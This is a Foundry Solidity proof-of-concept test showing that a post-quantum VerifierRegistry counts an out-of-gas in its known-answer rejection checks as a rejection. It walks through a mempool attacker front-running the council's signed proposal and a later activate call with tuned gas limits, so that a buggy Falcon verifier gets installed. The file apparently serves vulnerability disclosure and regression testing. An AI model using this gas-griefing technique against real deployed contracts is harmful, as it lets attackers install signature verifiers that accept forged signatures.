// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {console2} from "forge-std/console2.sol";
import {Base} from "../Base.t.sol";
import {Seal} from "../../src/seal/Seal.sol";
import {SealFactory} from "../../src/seal/SealFactory.sol";
import {VerifierRegistry} from "../../src/seal/VerifierRegistry.sol";
import {IPQVerifier} from "../../src/interfaces/IPQVerifier.sol";

// PoC: kat-negative-checks-fail-open-on-oog
// VerifierRegistry._passes counts an out-of-gas in a "must reject" check as a rejection. Whoever
// picks the gas (anyone relaying the governor's signed execute, anyone calling activate) can make
// the last check (changed signature) run out and still let the registry finish.
//   Tests 1 and 2 PASS while the bug exists (they assert the bad outcome) and FAIL once fixed.
//   Test 3 is a limit check that passes either way: the changed-message check can't be starved
//   when a rejection costs as much as an acceptance (true of Falcon, SLH-DSA, ML-DSA).
// Run: forge test --match-path test/poc/kat-negative-checks-fail-open-on-oog.t.sol -vv

/// TEST ONLY. Same "signatures" as MockPQVerifier("falcon"), but every verify burns `cost` gas
/// first, the way ETHFALCON spends ~1.4M-3.8M on SHAKE + NTT before its final norm check. So a
/// rejection costs as much as an acceptance, as with the real thing.
///   bug = 0: correct.
///   bug = 1: never checks signature byte 1 (the defect the KAT's changed-signature check exists for).
///   bug = 2: never checks message byte 0 (the defect the KAT's changed-message check exists for).
contract SlowFalcon is IPQVerifier {
    bytes32 constant DOMAIN = keccak256("falcon");
    uint256 public immutable cost;
    uint256 public immutable bug;

    constructor(uint256 cost_, uint256 bug_) {
        cost = cost_;
        bug = bug_;
    }

    function verify(bytes calldata publicKey, bytes calldata message, bytes calldata signature)
        external
        view
        returns (bool)
    {
        uint256 g = gasleft();
        while (g - gasleft() < cost) {}
        bytes memory want = _sign(publicKey, message);
        bytes memory got = signature;
        if (got.length != want.length) return false;
        if (bug == 1) got[1] = want[1];
        if (keccak256(got) == keccak256(want)) return true;
        if (bug == 2 && message.length > 0) {
            // also accepts a signature made for the message with bit 0 of byte 0 flipped
            bytes memory m = message;
            m[0] = m[0] ^ bytes1(0x01);
            return keccak256(got) == keccak256(_sign(publicKey, m));
        }
        return false;
    }

    function _sign(bytes memory publicKey, bytes memory message) internal pure returns (bytes memory) {
        return abi.encodePacked(keccak256(abi.encodePacked(DOMAIN, publicKey, message)), bytes8(0x5151515151515151));
    }
}

contract KatNegativeChecksFailOpenOnOog is Base {
    uint256 constant TX_CAP = 16_777_216 - 21_000; // EIP-7825 cap minus intrinsic gas: the most any tx can execute with

    bytes councilPk = bytes("council falcon");
    bytes councilBackup = bytes("council backup");
    address attacker = makeAddr("mempool attacker");

    VerifierRegistry r;
    Seal council;

    function _kat() internal view returns (VerifierRegistry.KnownAnswer memory k) {
        k.publicKey = bytes("known-answer public key");
        k.message = bytes("known-answer message");
        k.signature = falcon.sign(k.publicKey, k.message); // MockPQVerifier("falcon") scheme
    }

    /// A registry whose live Falcon verifier is a correct SlowFalcon costing `cost`, and a council Seal as governor.
    function _deploy(uint256 cost) internal {
        uint8[] memory algs = new uint8[](2);
        algs[0] = FALCON;
        algs[1] = SLH;
        address[] memory vs = new address[](2);
        vs[0] = address(new SlowFalcon(cost, 0));
        vs[1] = address(slh);
        VerifierRegistry.KnownAnswer[] memory kats = new VerifierRegistry.KnownAnswer[](2);
        kats[0] = _kat();
        kats[1] = _kat(slh);
        r = new VerifierRegistry(algs, vs, kats);
        SealFactory f = new SealFactory(r);
        bytes32 d = f.createDigest(keccak256(councilPk), SLH, keccak256(councilBackup));
        council = Seal(payable(f.createSeal(councilPk, SLH, keccak256(councilBackup), falcon.sign(councilPk, abi.encodePacked(d)))));
        r.setGovernor(address(council));
    }

    function _proposeCall(address v) internal view returns (bytes memory data, uint256 deadline) {
        VerifierRegistry.KnownAnswer memory empty;
        Seal.Call[] memory calls = _call(address(r), 0, abi.encodeCall(VerifierRegistry.propose, (FALCON, v, empty)));
        deadline = vm.getBlockTimestamp() + 1 hours;
        bytes memory sig = _signExec(council, councilPk, calls, deadline, 0);
        data = abi.encodeCall(Seal.execute, (calls, deadline, 0, councilPk, sig));
    }

    /// Gas limits in [lo, hi] (step) at which `target.call{gas}(data)` succeeds; state is rolled back.
    function _window(address target, bytes memory data, uint256 lo, uint256 hi, uint256 step)
        internal
        returns (uint256 first, uint256 last, uint256 hits)
    {
        for (uint256 g = lo; g <= hi; g += step) {
            uint256 snap = vm.snapshotState();
            (bool ok,) = target.call{gas: g}(data);
            vm.revertToState(snap);
            if (ok) {
                if (first == 0) first = g;
                last = g;
                ++hits;
            }
        }
    }

    function _signatureTampered(VerifierRegistry.KnownAnswer memory k) internal pure returns (bytes memory s) {
        s = bytes.concat(k.signature);
        s[1] = s[1] ^ bytes1(0x01);
    }

    // ---------------------------------------------------------------------------------------------
    // 1. Falcon at 2.5M gas (inside the expected 1.4M-3.8M). The council signs a proposal for a
    //    verifier that never checks signature byte 1. Submitted honestly, the KAT rejects it.
    //    A mempool watcher lands the same signed calldata with a tuned gas limit: the last check runs
    //    out of gas, counts as "rejected", and the proposal goes through. 30 days later the same trick
    //    beats the re-check in activate().
    // ---------------------------------------------------------------------------------------------
    function test_relayerTunedGas_installsVerifierThatFailsKat() public {
        _deploy(2_500_000);
        SlowFalcon buggy = new SlowFalcon(2_500_000, 1);
        (bytes memory data,) = _proposeCall(address(buggy));

        // Honest submission with all the gas a transaction can have: the KAT catches the bug.
        (bool ok, bytes memory ret) = address(council).call{gas: TX_CAP}(data);
        assertFalse(ok, "full gas must fail the KAT");
        assertEq(
            ret,
            abi.encodeWithSelector(
                Seal.CallFailed.selector, 0, abi.encodeWithSelector(VerifierRegistry.FailedKnownAnswer.selector, FALCON)
            )
        );

        (uint256 lo, uint256 hi, uint256 hits) = _window(address(council), data, 8_000_000, 11_500_000, 100_000);
        console2.log("propose: gas window where the KAT is skipped", lo, hi);
        console2.log("  successful gas limits at 100k steps", hits);
        assertGt(hits, 0);

        // The attacker front-runs with a gas limit inside the window.
        vm.prank(attacker);
        (ok,) = address(council).call{gas: (lo + hi) / 2}(data);
        assertTrue(ok, "tuned gas lets the proposal through");
        (address next,) = r.pending(FALCON);
        assertEq(next, address(buggy), "verifier that fails the KAT is now pending");

        // The council's own submission now just fails on the used nonce.
        (ok,) = address(council).call{gas: TX_CAP}(data);
        assertFalse(ok);

        vm.warp(vm.getBlockTimestamp() + 30 days);

        // Honest activate with full gas: the re-check catches it (and leaves it pending).
        (ok, ret) = address(r).call{gas: TX_CAP}(abi.encodeCall(VerifierRegistry.activate, (FALCON)));
        assertFalse(ok);
        assertEq(ret, abi.encodeWithSelector(VerifierRegistry.FailedKnownAnswer.selector, FALCON));

        bytes memory act = abi.encodeCall(VerifierRegistry.activate, (FALCON));
        (lo, hi, hits) = _window(address(r), act, 5_000_000, 8_500_000, 100_000);
        console2.log("activate: gas window where the re-check is skipped", lo, hi);
        assertGt(hits, 0);
        vm.prank(attacker);
        (ok,) = address(r).call{gas: (lo + hi) / 2}(act);
        assertTrue(ok);

        // BAD OUTCOME: the live Falcon verifier is one the KAT is supposed to refuse.
        assertEq(r.verifierOf(FALCON), address(buggy));
        VerifierRegistry.KnownAnswer memory k = r.knownAnswer(FALCON);
        assertTrue(r.verify(FALCON, k.publicKey, k.message, _signatureTampered(k)), "accepts the tampered KAT signature");
    }

    // ---------------------------------------------------------------------------------------------
    // 2. Falcon above ~4.1M gas: under the 2^24 transaction cap even the honest, full-gas proposal
    //    can't run the 4th Falcon verify (1 for execute + 3 for the KAT). The last check silently
    //    counts as passed; no attacker needed.
    // ---------------------------------------------------------------------------------------------
    function test_honestMaxGas_skipsLastCheck_whenFalconIsExpensive() public {
        uint256 cost = 4_150_000;
        _deploy(cost);
        SlowFalcon buggy = new SlowFalcon(cost, 1);
        (bytes memory data,) = _proposeCall(address(buggy));

        // Without the cap (40M), the KAT would have caught it.
        (bool ok,) = address(council).call{gas: 40_000_000}(data);
        assertFalse(ok, "with enough gas the KAT rejects it");

        // With the most gas a mainnet transaction can carry, it goes through.
        (ok,) = address(council).call{gas: TX_CAP}(data);
        assertTrue(ok, "at the tx cap the last check is skipped");
        (address next,) = r.pending(FALCON);
        assertEq(next, address(buggy));
    }

    // ---------------------------------------------------------------------------------------------
    // 3. Limit of the claim: when rejecting costs as much as accepting (true of Falcon, SLH-DSA and
    //    ML-DSA), the changed-MESSAGE check cannot be starved: once it runs out of gas, the 1/64 left
    //    is not enough to run the last check and finish. No gas limit gets a message-blind verifier in.
    // ---------------------------------------------------------------------------------------------
    function test_messageCheck_cannotBeStarved_withUniformCost() public {
        _deploy(2_000_000);
        SlowFalcon blind = new SlowFalcon(2_000_000, 2);
        (bytes memory data,) = _proposeCall(address(blind));
        // From "valid check runs out" to "message check completes", 25k steps.
        (,, uint256 hits) = _window(address(council), data, 4_000_000, 6_600_000, 25_000);
        // With full gas it is rejected.
        (bool ok,) = address(council).call{gas: TX_CAP}(data);
        assertFalse(ok);
        assertEq(hits, 0, "no gas limit lets a message-blind verifier through");
    }
}
